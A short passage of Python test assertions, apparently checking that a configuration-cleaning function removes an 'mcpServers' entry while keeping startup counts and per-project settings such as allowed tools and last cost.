    assert "mcpServers" in changed and "mcpServers" not in out and out["numStartups"] == 2
    assert out["projects"]["/p"] == {"allowedTools": [], "lastCost": 2}
    assert out["projects"]["/q"] == {}
    assert lc.after_run() == []  # nothing new
